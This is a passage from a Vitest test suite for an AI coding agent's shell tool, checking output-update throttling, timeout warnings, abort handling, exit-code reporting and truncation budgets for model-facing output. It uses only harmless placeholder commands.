        vi.useFakeTimers({ toFake: ['Date', 'setTimeout', 'clearTimeout'] });
        updateOutputMock = vi.fn();
      });
      afterEach(() => {
        vi.useRealTimers();
      });

      const start = (command: string, params: Partial<ShellToolParams> = {}) =>
        build(command, params).execute(mockAbortSignal, updateOutputMock);

      /** Starts a 20s-timeout foreground run wired for Ctrl+B promotion. */
      const startPromotable = (
        command: string,
        setPromoteAc: Mock,
        canPromote: () => boolean,
        signal = mockAbortSignal,
      ) =>
        (build(command, { timeout: 20_000 }) as ShellToolInvocation).execute(
          signal,
          updateOutputMock,
          undefined,
          undefined,
          setPromoteAc,
          canPromote,
        );

      /** startPromotable, asserting the promote controller is handed out a tick later. */
      const startArmed = async (
        command: string,
        canPromote: () => boolean = () => true,
      ) => {
        const setPromoteAbortController = vi.fn();
        const promise = startPromotable(
          command,
          setPromoteAbortController,
          canPromote,
        );
        await Promise.resolve();
        expect(setPromoteAbortController).toHaveBeenCalledOnce();
        return { promise };
      };

      /** Asserts the update count and, with `last`, the latest update. */
      const expectUpdates = (times: number, last?: unknown) => {
        expect(updateOutputMock).toHaveBeenCalledTimes(times);
        if (last !== undefined) {
          expect(updateOutputMock).toHaveBeenLastCalledWith(last);
        }
      };

      /** Emits a data chunk. */
      const emit = (chunk: string | AnsiOutput) =>
        mockShellOutputCallback({ type: 'data', chunk });

      it('should immediately show binary detection message and throttle progress', async () => {
        const promise = start('cat img');

        mockShellOutputCallback({ type: 'binary_detected' });
        expect(updateOutputMock).toHaveBeenCalledOnce();
        expect(updateOutputMock).toHaveBeenCalledWith(
          '[Binary output detected. Halting stream...]',
        );

        const progress = (bytesReceived: number) =>
          mockShellOutputCallback({ type: 'binary_progress', bytesReceived });
        progress(1024);
        expect(updateOutputMock).toHaveBeenCalledOnce();

        // Past the throttle interval, a SECOND progress event flushes the latest.
        await vi.advanceTimersByTimeAsync(OUTPUT_UPDATE_INTERVAL_MS + 1);
        progress(2048);
        expectUpdates(2, '[Receiving binary output... 2.0 KB received]');

        await settle(promise);
      });

      it('should throttle live text updates while preserving the latest output', async () => {
        const promise = start('npm test');

        // Leading edge fires immediately; the next chunk is suppressed.
        emit('line 1');
        expect(updateOutputMock).toHaveBeenCalledOnce();
        expect(updateOutputMock).toHaveBeenLastCalledWith('line 1');
        emit('line 2');
        expect(updateOutputMock).toHaveBeenCalledOnce();

        // The trailing flush emits 'line 2'.
        await vi.advanceTimersByTimeAsync(OUTPUT_UPDATE_INTERVAL_MS + 1);
        expectUpdates(2, 'line 2');

        // Past the window again, the next chunk fires immediately.
        await vi.advanceTimersByTimeAsync(OUTPUT_UPDATE_INTERVAL_MS + 1);
        emit('line 3');
        expectUpdates(3, 'line 3');

        await settle(promise, { output: 'line 1\nline 2\nline 3' });
      });

      it('should flush the last suppressed text chunk when the command goes quiet', async () => {
        const promise = start('long-running-cmd');

        // Leading edge, then a chunk suppressed within the throttle window.
        emit('progress: 0%');
        expect(updateOutputMock).toHaveBeenCalledOnce();
        emit('progress: 50%');
        expect(updateOutputMock).toHaveBeenCalledOnce();

        // The trailing flush fires with the latest suppressed chunk.
        await vi.advanceTimersByTimeAsync(OUTPUT_UPDATE_INTERVAL_MS + 1);
        expectUpdates(2, 'progress: 50%');

        await settle(promise, { output: 'progress: 50%' });
      });

      it('should coalesce 3+ rapid text chunks within a window into a single trailing flush', async () => {
        // Regression: after the leading edge, any number of chunks in a window
        // collapse into ONE trailing flush of the latest text; rescheduling per
        // chunk is wasteful and could push the flush past the original window.
        const promise = start('streaming-cmd');

        emit('chunk 1');
        expect(updateOutputMock).toHaveBeenCalledOnce();
        expect(updateOutputMock).toHaveBeenLastCalledWith('chunk 1');

        // Three rapid chunks: none fires synchronously, nor the flush yet.
        await vi.advanceTimersByTimeAsync(50);
        emit('chunk 2');
        await vi.advanceTimersByTimeAsync(50);
        emit('chunk 3');
        await vi.advanceTimersByTimeAsync(50);
        emit('chunk 4');
        expect(updateOutputMock).toHaveBeenCalledOnce();

        // The single trailing flush fires once with the LATEST chunk.
        await vi.advanceTimersByTimeAsync(OUTPUT_UPDATE_INTERVAL_MS + 1);
        expectUpdates(2, 'chunk 4');

        await settle(promise, { output: 'chunk 1chunk 2chunk 3chunk 4' });
      });

      it('should cancel a pending trailing flush when the command completes', async () => {
        // A trailing flush pending at settle MUST be cancelled, or it fires
        // after `execute()` returns: a phantom updateOutput against stale
        // `cumulativeOutput`, racing a consumer that has moved on.
        const promise = start('quick-cmd');

        emit('first');
        expect(updateOutputMock).toHaveBeenCalledOnce();
        emit('second');
        expect(updateOutputMock).toHaveBeenCalledOnce();

        // Resolve BEFORE the throttle window elapses.
        await settle(promise, { output: 'first\nsecond' });

        await vi.advanceTimersByTimeAsync(OUTPUT_UPDATE_INTERVAL_MS * 2);
        expect(updateOutputMock).toHaveBeenCalledOnce();
      });

      it('should not fire a duplicate trailing flush after a leading-edge update', async () => {
        // `doUpdate()` is the single point cancelling a pending trailing flush,
        // so a leading-edge update never lets a duplicate escape. End-to-end:
        // suppress → flush → leading edge → suppress → flush, no duplicates.
        const promise = start('multi-window-cmd');

        // Window 1: leading-edge 'a', then 'b' suppressed and flushed.
        emit('a');
        expectUpdates(1, 'a');
        await vi.advanceTimersByTimeAsync(100);
        emit('b');
        expect(updateOutputMock).toHaveBeenCalledTimes(1);
        await vi.advanceTimersByTimeAsync(OUTPUT_UPDATE_INTERVAL_MS);
        expectUpdates(2, 'b');

        // Window 2: 'c' takes the leading edge; a failure to cancel a future
        // timer would show up as duplicates below.
        await vi.advanceTimersByTimeAsync(OUTPUT_UPDATE_INTERVAL_MS + 1);
        emit('c');
        expectUpdates(3, 'c');
        await vi.advanceTimersByTimeAsync(50);
        emit('d');
        expect(updateOutputMock).toHaveBeenCalledTimes(3);
        await vi.advanceTimersByTimeAsync(OUTPUT_UPDATE_INTERVAL_MS);
        expectUpdates(4, 'd');

        // A long quiet period: no late updates from zombie timers.
        await vi.advanceTimersByTimeAsync(OUTPUT_UPDATE_INTERVAL_MS * 5);
        expect(updateOutputMock).toHaveBeenCalledTimes(4);

        await settle(promise, { output: 'abcd' });
      });

      it('should cancel a pending trailing flush when the abort signal fires', async () => {
        // A cancel (or timeout) with a flush pending must cancel the timer,
        // or a stale frame flashes before the result settles `aborted: true`.
        const ac = new AbortController();
        const promise = build('sleep 1').execute(ac.signal, updateOutputMock);

        emit('partial');
        expect(updateOutputMock).toHaveBeenCalledOnce();
        emit('more partial');
        expect(updateOutputMock).toHaveBeenCalledOnce();

        // Abort cancels the timer synchronously.
        ac.abort();
        await vi.advanceTimersByTimeAsync(OUTPUT_UPDATE_INTERVAL_MS * 2);
        expect(updateOutputMock).toHaveBeenCalledOnce();

        await settle(promise, {
          output: 'partial',
          exitCode: null,
          signal: 15,
          aborted: true,
        });

        // Even after settle + further time, no late update.
        await vi.advanceTimersByTimeAsync(OUTPUT_UPDATE_INTERVAL_MS * 2);
        expect(updateOutputMock).toHaveBeenCalledOnce();
      });

      it('should warn shortly before a foreground command times out', async () => {
        const { promise } = await startArmed('slow-build');

        await vi.advanceTimersByTimeAsync(4_999);
        expect(updateOutputMock).not.toHaveBeenCalled();

        await vi.advanceTimersByTimeAsync(1);
        expect(updateOutputMock).toHaveBeenCalledOnce();
        for (const text of ['about to time out', 'Ctrl+B']) {
          expect(updateOutputMock).toHaveBeenLastCalledWith(
            expect.stringContaining(text),
          );
        }

        emit('still running');
        await vi.advanceTimersByTimeAsync(OUTPUT_UPDATE_INTERVAL_MS + 1);
        expect(updateOutputMock).toHaveBeenCalledTimes(2);
        for (const text of ['still running', 'Ctrl+B']) {
          expect(updateOutputMock).toHaveBeenLastCalledWith(
            expect.stringContaining(text),
          );
        }

        await settle(promise, { output: 'still running' });
      });

      it('should append the foreground timeout warning to ANSI output', async () => {
        const { promise } = await startArmed('ansi-slow-build');

        emit(ansiChunk('still running'));
        expect(updateOutputMock).toHaveBeenCalledOnce();

        await vi.advanceTimersByTimeAsync(5_000);

        expect(updateOutputMock).toHaveBeenCalledTimes(2);
        const warningFrame = updateOutputMock.mock.calls.at(-1)?.[0] as {
          ansiOutput: AnsiOutput;
        };
        expect(warningFrame.ansiOutput.at(-1)?.[0]).toMatchObject({
          text: expect.stringContaining('about to time out'),
          bold: true,
          fg: '#ff5555',
        });

        await settle(promise, { output: 'still running' });
      });

      it('should not show the Ctrl+B warning when promotion is ambiguous', async () => {
        const { promise } = await startArmed(
          'ambiguous-slow-build',
          () => false,
        );

        await vi.advanceTimersByTimeAsync(5_000);
        expect(updateOutputMock).not.toHaveBeenCalled();

        await settle(promise, { output: 'done' });
      });

      it('should suppress a stale Ctrl+B warning if promotion becomes ambiguous before the timer fires', async () => {
        let canPromote = true;
        const { promise } = await startArmed(
          'stale-warning-slow-build',
          () => canPromote,
        );

        await vi.advanceTimersByTimeAsync(4_999);
        canPromote = false;
        await vi.advanceTimersByTimeAsync(1);
        expect(updateOutputMock).not.toHaveBeenCalled();

        await settle(promise, { output: 'done' });
      });

      it('schedules the warning against the real timeout clock', async () => {
        mockShellExecutionService.mockImplementationOnce(
          (_cmd, _cwd, callback) => {
            mockShellOutputCallback = callback;
            vi.advanceTimersByTime(6_000);
            return {
              pid: 12345,
              result: new Promise((resolve) => {
                resolveExecutionPromise = resolve;
              }),
            };
          },
        );
        const { promise } = await startArmed('slow-spawn');

        await vi.advanceTimersByTimeAsync(0);
        expect(updateOutputMock).toHaveBeenCalledOnce();
        expect(updateOutputMock).toHaveBeenLastCalledWith(
          expect.stringContaining('about to time out'),
        );

        await settle(promise, { output: 'done' });
      });

      it('should not show the Ctrl+B warning outside interactive mode', async () => {
        (mockConfig.isInteractive as Mock).mockReturnValue(false);
        const promise = startPromotable('headless-build', vi.fn(), () => true);
        await Promise.resolve();

        await vi.advanceTimersByTimeAsync(5_000);
        expect(updateOutputMock).not.toHaveBeenCalled();

        await settle(promise, { output: 'done' });
      });

      it('should not show the Ctrl+B warning when no promote callback is wired', async () => {
        const promise = start('direct-core-build', { timeout: 20_000 });
        await Promise.resolve();

        await vi.advanceTimersByTimeAsync(5_000);
        expect(updateOutputMock).not.toHaveBeenCalled();

        await settle(promise, { output: 'done' });
      });

      it('should cancel the near-timeout warning when the command completes early', async () => {
        const promise = startPromotable('quick-cmd', vi.fn(), () => true);
        await Promise.resolve();

        await vi.advanceTimersByTimeAsync(1_000);
        await settle(promise, { output: 'done' });

        await vi.advanceTimersByTimeAsync(10_000);
        expect(updateOutputMock).not.toHaveBeenCalled();
      });

      it('should not arm the near-timeout warning after an abort that happens before the shell handle is ready', async () => {
        const ac = new AbortController();
        const setPromoteAbortController = vi.fn();
        let resolveShellHandle: (handle: {
          pid: number;
          result: Promise<ShellExecutionResult>;
        }) => void;
        mockShellExecutionService.mockImplementationOnce(
          (_cmd, _cwd, callback) => {
            mockShellOutputCallback = callback;
            return new Promise((resolve) => {
              resolveShellHandle = resolve;
            });
          },
        );
        const promise = startPromotable(
          'slow-spawn',
          setPromoteAbortController,
          () => true,
          ac.signal,
        );

        ac.abort();
        resolveShellHandle!({
          pid: 12345,
          result: new Promise((resolve) => {
            resolveExecutionPromise = resolve;
          }),
        });
        await Promise.resolve();
        await Promise.resolve();
        expect(setPromoteAbortController).not.toHaveBeenCalled();

        await vi.advanceTimersByTimeAsync(5_000);
        expect(updateOutputMock).not.toHaveBeenCalled();

        await settle(promise, {
          output: 'partial',
          exitCode: null,
          signal: 15,
          aborted: true,
        });
      });

      it('should clean up a pending trailing flush if execute() rejects', async () => {
        // The service can throw before resolving (e.g. PTY dynamic import
        // failure): the error propagates and no timer survives to fire a late
        // update (no chunk or near-timeout warning can precede the handle).
        const ac = new AbortController();
        mockShellExecutionService.mockImplementationOnce(() => {
          throw new Error('pty-import-failed');
        });

        await expect(
          build('pty-cmd', { timeout: 20_000 }).execute(
            ac.signal,
            updateOutputMock,
          ),
        ).rejects.toThrow('pty-import-failed');

        // Aborting afterwards must not crash or update (no listener leak).
        ac.abort();
        await vi.advanceTimersByTimeAsync(5_000);
        expect(updateOutputMock).not.toHaveBeenCalled();
      });

      it('should pass ANSI chunks through immediately without throttling', async () => {
        const promise = start('interactive-cmd');

        // Both ANSI chunks fire updateOutput immediately, back-to-back.
        emit(ansiChunk('Hello'));
        emit(ansiChunk('World'));

        expect(updateOutputMock).toHaveBeenCalledTimes(2);

        await settle(promise);
      });
    });

    it.each([0, 1])(
      'omits repeated command source from nested shell results (exit %i)',
      async (exitCode) => {
        const command = 'echo ' + 'large-script-source'.repeat(3000);
        const invocation = build(command);
        const promise = runWithToolCallSource({ kind: 'code_mode' }, () =>
          invocation.execute(mockAbortSignal),
        );
        resolveShellExecution({
          output: 'diagnostic output',
          exitCode,
          error: null,
        });
        const result = await promise;
        expectText(
          result.llmContent,
          ['diagnostic output', `Exit Code: ${exitCode}`],
          ['large-script-source'],
        );
        expect(String(result.llmContent).length).toBeLessThan(1000);
        const receipt = String(result.llmContent);
        expect(result.projectCodeModeShell?.(receipt)).toMatchObject({
          output: 'diagnostic output',
          exit_code: exitCode,
        });
        expect(
          result.projectCodeModeShell?.(receipt + '\n\nHook advice'),
        ).toMatchObject({
          output: 'diagnostic output',
          notices: expect.arrayContaining(['Hook advice']),
        });
        expect(
          result.projectCodeModeShell?.('A shorter summary'),
        ).toMatchObject({
          output: '',
          notices: ['A shorter summary'],
          truncated: true,
        });
        if (exitCode !== 0) {
          expectText(
            result.error?.message,
            ['diagnostic output'],
            ['large-script-source'],
          );
        }
      },
    );

    it('keeps runner capture guidance separate from identical process output in Code Mode', async () => {
      const notice = '[Output exceeded the maximum captured size]';
      const promise = runWithToolCallSource({ kind: 'code_mode' }, () =>
        build('printf result').execute(mockAbortSignal),
      );
      resolveShellExecution({
        output: `${notice}\n\n${notice}`,
        capturePreview: { output: notice, notice },
        outputCaptureLimitExceeded: true,
        exitCode: 0,
      });
      const result = await promise;
      expect(
        result.projectCodeModeShell?.(String(result.llmContent)),
      ).toMatchObject({
        output: notice,
        notices: expect.arrayContaining([notice]),
        truncated: true,
      });
    });

    it.each(['failed output', ''])(
      'reports a foreground non-zero exit with output %j as a tool error',
      async (output) => {
        const result = await runFg('failing-command', { output, exitCode: 3 });

        expect(shellResultText(result.returnDisplay)).toBe(
          output || 'Command exited with code: 3',
        );
        expect(result.error).toEqual({
          message: expect.stringContaining('Exit Code: 3'),
          type: ToolErrorType.SHELL_EXECUTE_ERROR,
        });
        expect(result.error?.message).toContain(
          output || 'Output (stdout and stderr combined): (empty)',
        );
        expect(result.returnDisplay).toMatchObject({
          type: 'shell_result',
          version: 1,
          outcome: 'failed',
          output,
          exitCode: 3,
        });
      },
    );

    /** A foreground run killed by SIGTERM (numeric code 15), not by us. */
    const SIGTERMED = { output: '', exitCode: null, signal: 15 };
    /** The tool error a signal-terminated foreground run reports. */
    const SIGNAL_15_ERROR = {
      message: expect.stringContaining('Signal: 15'),
      type: ToolErrorType.SHELL_EXECUTE_ERROR,
    };

    it('reports a foreground signal termination as a tool error', async () => {
      const result = await runFg('signal-terminated-command', SIGTERMED);

      expect(result.error).toEqual(SIGNAL_15_ERROR);
      expect(shellResultText(result.returnDisplay)).toBe(
        'Command terminated by signal: 15',
      );
    });

    it('keeps a successful PTY exit code successful with signal 0 metadata', async () => {
      const result = await runFg('pty-cleanup-command', {
        output: 'completed',
        exitCode: 0,
        signal: 0,
      });

      expect(result.error).toBeUndefined();
      expect(result.llmContent).toContain(
        'Output (stdout and stderr combined): completed',
      );
      expect(result.returnDisplay).toEqual({
        type: 'shell_result',
        version: 1,
        text: 'completed',
        output: 'completed',
        directory: '/test/dir',
        exitCode: 0,
        signal: 0,
        pid: 12345,
        error: null,
        outcome: 'completed',
        notices: [],
        truncated: false,
        outputFiles: [],
      });
    });

    it('reports a PTY signal termination as a tool error', async () => {
      const result = await runFg('pty-signal-terminated-command', {
        output: '',
        exitCode: 0,
        signal: 15,
      });

      expect(result.error).toEqual(SIGNAL_15_ERROR);
    });

    it('does not report a user-cancelled signal as a tool error', async () => {
      const result = await runFg('cancelled-command', {
        ...SIGTERMED,
        aborted: true,
      });

      expect(result.error).toBeUndefined();
      expect(result.llmContent).toContain('Command was cancelled');
      expect(result.returnDisplay).toMatchObject({
        outcome: 'cancelled',
        output: '',
        signal: 15,
      });
    });

    it.each([
      'grep pattern file',
      'rg pattern file',
      'diff before after',
      'test -f missing',
      '[ -f missing ]',
      '[[ -f missing ]]',
      '"C:\\\\tools\\\\grep.exe" pattern file',
    ])('does not report exit 1 from %s as a tool error', async (command) => {
      const result = await runFg(command, {
        output: 'negative result',
        exitCode: 1,
      });

      expect(result.error).toBeUndefined();
      expect(result.llmContent).toContain('Exit Code: 1');
      expect(result.returnDisplay).toMatchObject({
        outcome: 'completed',
        exitCode: 1,
        error: null,
      });
    });

    it('does not report exit 1 from a pipeline ending in grep as a tool error', async () => {
      const result = await runFg('ps aux | grep missing-process', {
        output: '',
        exitCode: 1,
      });

      expect(result.error).toBeUndefined();
      expect(result.llmContent).toContain('Exit Code: 1');
    });

    it.each([
      [
        'reports exit 1 from find as a tool error',
        'find missing-directory',
        'find: missing-directory: No such file or directory',
        1,
      ],
      [
        'does not exempt exit 1 from a mixed compound command',
        'false && ps aux | grep pattern',
        '',
        1,
      ],
      [
        'reports exit 2 from an allowlisted command as a tool error',
        'grep pattern file',
        'grep failed',
        2,
      ],
    ])('%s', async (_title, command, output, exitCode) => {
      const result = await runFg(command, { output, exitCode });

      expect(result.error?.type).toBe(ToolErrorType.SHELL_EXECUTE_ERROR);
    });

    describe('output truncation threshold', () => {
      const TRUNCATED = 'Tool output was too large and has been truncated';
      const ADVISORY = 'this foreground command ran for 60s';
      const recordReminderReserve = 2 + SHELL_RECORD_ARTIFACT_REMINDER.length;

      /** Runs `mid-output-cmd` to `output`/`exitCode` after 60s of faked Date/performance (so the advisory appends). */
      const runPastAdvisory = (output: string, exitCode = 0) => {
        fakeTimers({ toFake: ['Date', 'performance'] });
        return runFg(
          'mid-output-cmd',
          { output, exitCode },
          { advanceMs: 60_000 },
        );
      };

      it('keeps the 30k Shell default when no threshold is configured', () => {
        expect(shellTool.maxOutputChars).toBe(30_000);
      });

      it.each([25_000, 10_000, 100_000, Number.POSITIVE_INFINITY])(
        'exposes the explicit threshold %s to the scheduler',
        (threshold) => {
          setExplicitThreshold(threshold);

          expect(shellTool.maxOutputChars).toBe(threshold);
        },
      );

      it('passes the 30k Shell default to output truncation', async () => {
        const spy = await spyTruncation();

        await runFg('large-output-cmd', { output: 'x'.repeat(35_000) });

        expect(spy).toHaveBeenCalledWith(
          mockConfig,
          ShellTool.Name,
          expect.any(String),
          expect.objectContaining({
            threshold: 30_000 - recordReminderReserve,
          }),
        );
      });

      it('keeps 40k model-facing output when the explicit threshold is 100k', async () => {
        setExplicitThreshold(100_000);
        const output = 'x'.repeat(40_000);
        const result = await runFg('large-output-cmd', { output, exitCode: 0 });

        expectText(result.llmContent, [output], [TRUNCATED]);
        expect(result.persistedOutputFiles).toBeUndefined();
      });

      it('does not persist a raw capture preview as full output', async () => {
        const truncationModule = await import('./truncation.js');
        const spy = vi
          .spyOn(truncationModule, 'truncateToolOutput')
          .mockResolvedValue({
            content: 'Full output saved to /tmp/preview.output; use read_file.',
            outputFile: '/tmp/preview.output',
          });
        const capture: ShellRawCaptureSink = {
          write: vi.fn().mockResolvedValue(undefined),
          finish: vi.fn().mockResolvedValue(undefined),
          setStarted: vi.fn(),
          setProcessResult: vi.fn(),
        };
        const output = 'x'.repeat(64 * 1024);
        try {
          const invocation = shellTool.build({
            command: 'large-output-cmd',
            is_background: false,
          }) as ShellToolInvocation;
          const pending = invocation.execute(
            mockAbortSignal,
            undefined,
            undefined,
            undefined,
            undefined,
            undefined,
            capture,
          );
          resolveShellExecution({ output, exitCode: 0 });
          const result = await pending;

          expect(spy).not.toHaveBeenCalled();
          expect(result.llmContent).toContain(output);
          expect(result.llmContent).not.toContain('/tmp/preview.output');
          expect(result.llmContent).not.toContain('read_file');
          expect(result.persistedOutputFiles).toBeUndefined();
          expect(result.returnDisplay).toMatchObject({ outputFiles: [] });
          expect(mockShellExecutionService.mock.calls[0][5]).toMatchObject({
            maxBufferedOutputBytes: 64 * 1024,
          });
          expect(capture.setProcessResult).toHaveBeenCalledWith(
            expect.objectContaining({ output, exitCode: 0 }),
          );
        } finally {
          spy.mockRestore();
        }
      });

      it('tells the model when leftover processes were stopped', async () => {
        const result = await runFg('server & echo started', {
          output: 'started',
          exitCode: 0,
          leftoversStopped: true,
        });
        expectText(
          result.llmContent,
          ['started', SHELL_LEFTOVERS_STOPPED_NOTICE],
          [],
        );
      });

      it('passes an explicit low threshold to output truncation', async () => {
        setExplicitThreshold(10_000);
        const outputFile = '/tmp/qwen-temp/shell-output.txt';
        const truncatedContent =
          'Tool output was too large and has been truncated.';
        const spy = await spyTruncation({
          content: truncatedContent,
          outputFile,
        });

        const result = await runFg('large-output-cmd', {
          output: 'x'.repeat(15_000),
        });

        expect(spy).toHaveBeenCalledWith(
          mockConfig,
          ShellTool.Name,
          expect.any(String),
          expect.objectContaining({
            threshold: 10_000 - recordReminderReserve,
            previewChars: 4000,
            lines: Number.POSITIVE_INFINITY,
          }),
        );
        expect(result.llmContent).toContain(truncatedContent);
        expect(result.persistedOutputFiles).toEqual([outputFile]);
        expect(result.returnDisplay).toMatchObject({
          outputFiles: [outputFile],
        });
      });

      it('limits the preview budget to an explicit threshold below 4k', async () => {
        setExplicitThreshold(1000);
        const spy = await spyTruncation();

        await runFg('large-output-cmd', { output: 'x'.repeat(5000) });

        expect(spy).toHaveBeenCalledWith(
          mockConfig,
          ShellTool.Name,
          expect.any(String),
          expect.objectContaining({
            threshold: 1000 - recordReminderReserve,
            previewChars: 1000 - recordReminderReserve,
          }),
        );
      });

      describe('outputBudgetApplied', () => {
        // The scheduler's generic spill gate sits at the GLOBAL threshold (25k
        // default) + 3k headroom ≈ 28k, below Shell's 30k budget. Output in
        // that window needs the marker even when nothing was cut, or the gate
        // re-bounds it head-only and the preview collapses to a short head.
        it('marks a body that fits the threshold, leaving it untouched', async () => {
          const output = 'x'.repeat(29_000);
          const result = await runFg('mid-output-cmd', { output, exitCode: 0 });

          expect(result.outputBudgetApplied).toBe(true);
          expect(result.llmContent).toContain(output);
          expect(result.persistedOutputFiles).toBeUndefined();
        });

        it('marks a body that exceeded the threshold', async () => {
          const result = await runFg('large-output-cmd', {
            output: 'x'.repeat(35_000),
            exitCode: 0,
          });

          expect(result.outputBudgetApplied).toBe(true);
        });

        // The scheduler skips its error gate only when `error.message` is still
        // byte-for-byte the marked body, so this identity is load-bearing.
        it('marks a non-zero exit and reports the same text as error.message', async () => {
          const result = await runFg('failing-cmd', {
            output: 'y'.repeat(29_000),
            exitCode: 1,
          });

          expect(result.outputBudgetApplied).toBe(true);
          expect(result.error?.message).toBe(result.llmContent);
        });

        it('leaves an explicit background launch unmarked', async () => {
          const result = await runBg('sleep 100');

          // Assert the receipt first: `toBeUndefined` alone would also pass
          // for a result that never reached this path.
          expect(result.llmContent).toContain('Background shell started.');
          expect(result.outputBudgetApplied).toBeUndefined();
        });

        it('marks a timed-out foreground body carrying the partial output', async () => {
          // The scheduler's timeout branch stands its gate down for a marked
          // body, so the marker alone decides whether a ~29k timed-out body
          // reaches the model whole.
          const partial = 'x'.repeat(29_000);
          stubAbortSignal(timedOutSignal());

          const result = await runFg(
            'long-running-command',
            { output: partial, exitCode: null, aborted: true },
            { timeout: 5000 },
          );

          expect(result.error?.type).toBe(ToolErrorType.EXECUTION_TIMEOUT);
          expect(result.outputBudgetApplied).toBe(true);
          expect(result.llmContent).toContain(partial);
          // The timeout error.message is deliberately the short summary alone,
          // so the marker is the only bound signal on this path.
          expect(result.error?.message).not.toBe(result.llmContent);
        });

        it('reserves the appended advisory out of the body budget', async () => {
          // The long-run advisory is appended AFTER in-tool sizing, so it comes
          // out of the body budget; otherwise the per-tool pass re-bounds the
          // assembled string under a second policy. The ~100-char header puts
          // 29_700 in the (budget - advisory, budget] band sized as over-budget.
          const output = 'x'.repeat(29_700);
          const result = await runPastAdvisory(output);

          expect(result.outputBudgetApplied).toBe(true);
          // Without the reservation the body would fit whole and the advisory
          // would push the assembled string past the budget.
          expectText(result.llmContent, [ADVISORY], [output]);
          expect(String(result.llmContent).length).toBeLessThanOrEqual(30_000);
        });

        it('reserves the appended attribution warning out of the body budget', async () => {
          // The attribution warning is the other appended half: a commit body
          // that fits 30k alone but not with the warning must be sized as
          // over-budget, or the assembled string exceeds what the marker
          // vouches for. The ~121-char header puts 29,850 in that band.
          const longMessage = `notes exploded: ${'x'.repeat(300)}`;
          const output = 'x'.repeat(29_850);
          const result = await commitWithNoteFailure(longMessage, output);

          expect(result.outputBudgetApplied).toBe(true);
          expect(result.llmContent).toContain(
            `AI attribution note skipped: ${longMessage.slice(0, 120)}.`,
          );
          // Sized as over-budget: raw output gone, sentinel present, and body +
          // warning still fits the declared budget.
          expect(String(result.llmContent)).not.toContain(output);
          expect(result.llmContent).toContain(TRUNCATED);
          expect(String(result.llmContent).length).toBeLessThanOrEqual(30_000);
        });

        it('still delivers a band-fitting body whole with the advisory', async () => {
          // Guards against over-shrinking: a body comfortably under
          // budget-minus-advisory is delivered whole, advisory included.
          const output = 'x'.repeat(29_000 - recordReminderReserve);
          const result = await runPastAdvisory(output);

          expect(result.outputBudgetApplied).toBe(true);
          expectText(result.llmContent, [output, ADVISORY], [TRUNCATED]);
          expect(String(result.llmContent).length).toBeLessThanOrEqual(30_000);
        });

        it('keeps a sub-advisory explicit threshold from disarming the pass it marks', async () => {
          // Regression: the reservation subtracts the advisory size from an
          // explicit threshold that can be below it (no schema minimum); at
          // `threshold <= 0` truncateToolOutput returns the body untouched while
          // the unconditional marker still vouches for it, standing the
          // scheduler's failure-path gate down. The clamp keeps the pass running.
          setExplicitThreshold(100);
          const output = 'x'.repeat(5_000);
          // Past 60s, so the ~619-char reservation exceeds the 100-char threshold.
          const result = await runPastAdvisory(output, 3);

          // On failure error.message IS llmContent, so the sentinel on the body
          // is the only bound the model sees.
          expect(result.error?.type).toBe(ToolErrorType.SHELL_EXECUTE_ERROR);
          expect(result.error?.message).toBe(result.llmContent);
          expect(result.outputBudgetApplied).toBe(true);
          expect(result.llmContent).toContain(TRUNCATED);
          expect(String(result.llmContent)).not.toContain(output);
          expect(result.persistedOutputFiles?.length).toBeGreaterThan(0);
        });

        it('keeps the exit-code line when the reservation would eat a sub-advisory threshold', async () => {
          // Companion pin: at an explicit 600-char threshold the ~620-char
          // reservation would leave a 1-char preview keeping neither the rows
          // nor the trailing `Exit Code:` line. Capping the reservation at half
          // the threshold keeps the exit-code line in the tail preview.
          setExplicitThreshold(600);
          const output = 'x'.repeat(5_000);
          const result = await runPastAdvisory(output, 3);

          expect(result.outputBudgetApplied).toBe(true);
          expectText(result.llmContent, [ADVISORY, TRUNCATED]);
          expect(String(result.llmContent)).not.toContain(output);
          expect(result.llmContent).toContain('Exit Code: 3');
        });
      });
    });

    it('preserves full successful display for hooks before preview compaction', async () => {
      const output =
        'A'.repeat(20_000) + '\nHOOK_MIDDLE_SENTINEL\n' + 'B'.repeat(20_000);
      const result = await runFg('printf large-output', {
        output,
        exitCode: 0,
      });

      expect(result.error).toBeUndefined();
      expect(shellResultText(result.returnDisplay)).toContain(output);
      expect(result.returnDisplay).toMatchObject({
        output,
        truncated: false,
      });
      expect(result.outputBudgetApplied).toBe(true);
      expect(result.persistedOutputFiles?.length).toBeGreaterThan(0);
      expect(result.llmContent).not.toContain('HOOK_MIDDLE_SENTINEL');
    });

    it('retains command diagnostics when the nested shell cannot save its full output', async () => {
      const receipt = 'Truncated output: FATAL (session disk budget exhausted)';
      await spyTruncation({ content: receipt });
      const result = await runWithToolCallSource({ kind: 'code_mode' }, () =>
        runFg('large-output-cmd', {
          output: 'x'.repeat(100_000) + 'FATAL',
          exitCode: 7,
        }),
      );
      const value = result.projectCodeModeShell?.(String(result.llmContent));
      expect(value?.output).toMatch(/^x+FATAL$/);
      expect(value?.output.length).toBeLessThanOrEqual(4_000);
      expect(value).toMatchObject({
        exit_code: 7,
        truncated: true,
        notices: expect.arrayContaining([receipt]),
      });
    });

    it('retains shell truncation without an artifact and records the persistence decision', async () => {
      const originalOutput = 'A'.repeat(30_001);
      const shortenedContent =
        'Tool output was too large and has been truncated.\n[mocked truncated body]\n[Note: Could not save full output to file]';
      await spyTruncation({ content: shortenedContent });

      const result = await runFg('large-output-cmd', {
        output: originalOutput,
      });

      expectText(result.llmContent, [shortenedContent], [originalOutput]);
      expect(result.persistedOutputFiles).toEqual([]);
    });

    describe('long-running foreground hint', () => {
      // Auto-bg advisory at effectiveTimeout / 2 (60_000ms for the default
      // 120s, assumed below): fires on success AND error, is suppressed on
      // user-cancel / timeout / external signal (own messaging), never fires
      // on the background path. `performance` is faked because shell.ts times
      // with monotonic `performance.now()` (near zero under
      // `advanceTimersByTimeAsync` otherwise); `Date` keeps the streaming
      // throttle's `lastUpdateTime` and other Date callers deterministic.
      beforeEach(() => {
        vi.useFakeTimers({ toFake: ['Date', 'performance'] });
      });
      afterEach(() => {
        vi.useRealTimers();
      });

      const HINT = 'foreground command ran for';

      /** runFg that advances `advanceMs` of fake time before settling. */
      /** runFg after `advanceMs` of fake time; a string `result` is a clean exit's output. */
      const runFor = (
        advanceMs: number,
        command: string,
        result: string | Partial<ShellExecutionResult>,
        params: Partial<ShellToolParams> = {},
      ) =>
        runFg(
          command,
          typeof result === 'string' ? { output: result } : result,
          { advanceMs, ...params },
        );

      /** Asserts the 60s advisory reached both the model and the user's display. */
      const expectHintShown = (result: ToolResult) => {
        expect(result.returnDisplay).toMatchObject({
          type: 'shell_result',
